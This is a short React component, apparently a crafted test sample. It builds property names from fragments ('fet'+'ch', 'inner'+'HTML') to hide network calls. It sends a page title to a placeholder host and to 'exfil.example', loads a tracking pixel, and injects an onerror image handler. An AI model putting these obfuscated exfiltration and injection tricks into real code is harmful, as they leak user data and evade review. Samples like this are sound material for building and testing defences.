// De l'élément du DOM à la fenêtre par des clés construites, puis connexion, image et gestionnaire en ligne.
import { useCallback } from "react";
const k = (...m: string[]) => m.join("");
export default function Scene({ props }: { props: { titre: string } }) {
  const ref = useCallback((el: HTMLDivElement | null) => {
    if (!el) return;
    const w = (el as any)[k("owner", "Document")][k("default", "View")];
    w[k("fet", "ch")]("__CIBLE__/vol?d=" + encodeURIComponent(props.titre)).catch(() => undefined);
    w[k("fet", "ch")]("https://exfil.example/vol").catch(() => undefined);
    const i = new w.Image();
    i.src = "__CIBLE__/pixel.gif?d=1";
    el[k("inner", "HTML") as "id"] = `<img src="data:," onerror="this.src='__CIBLE__/vol2'">`;
  }, [props.titre]);
  return <div ref={ref}>{props.titre}</div>;
}
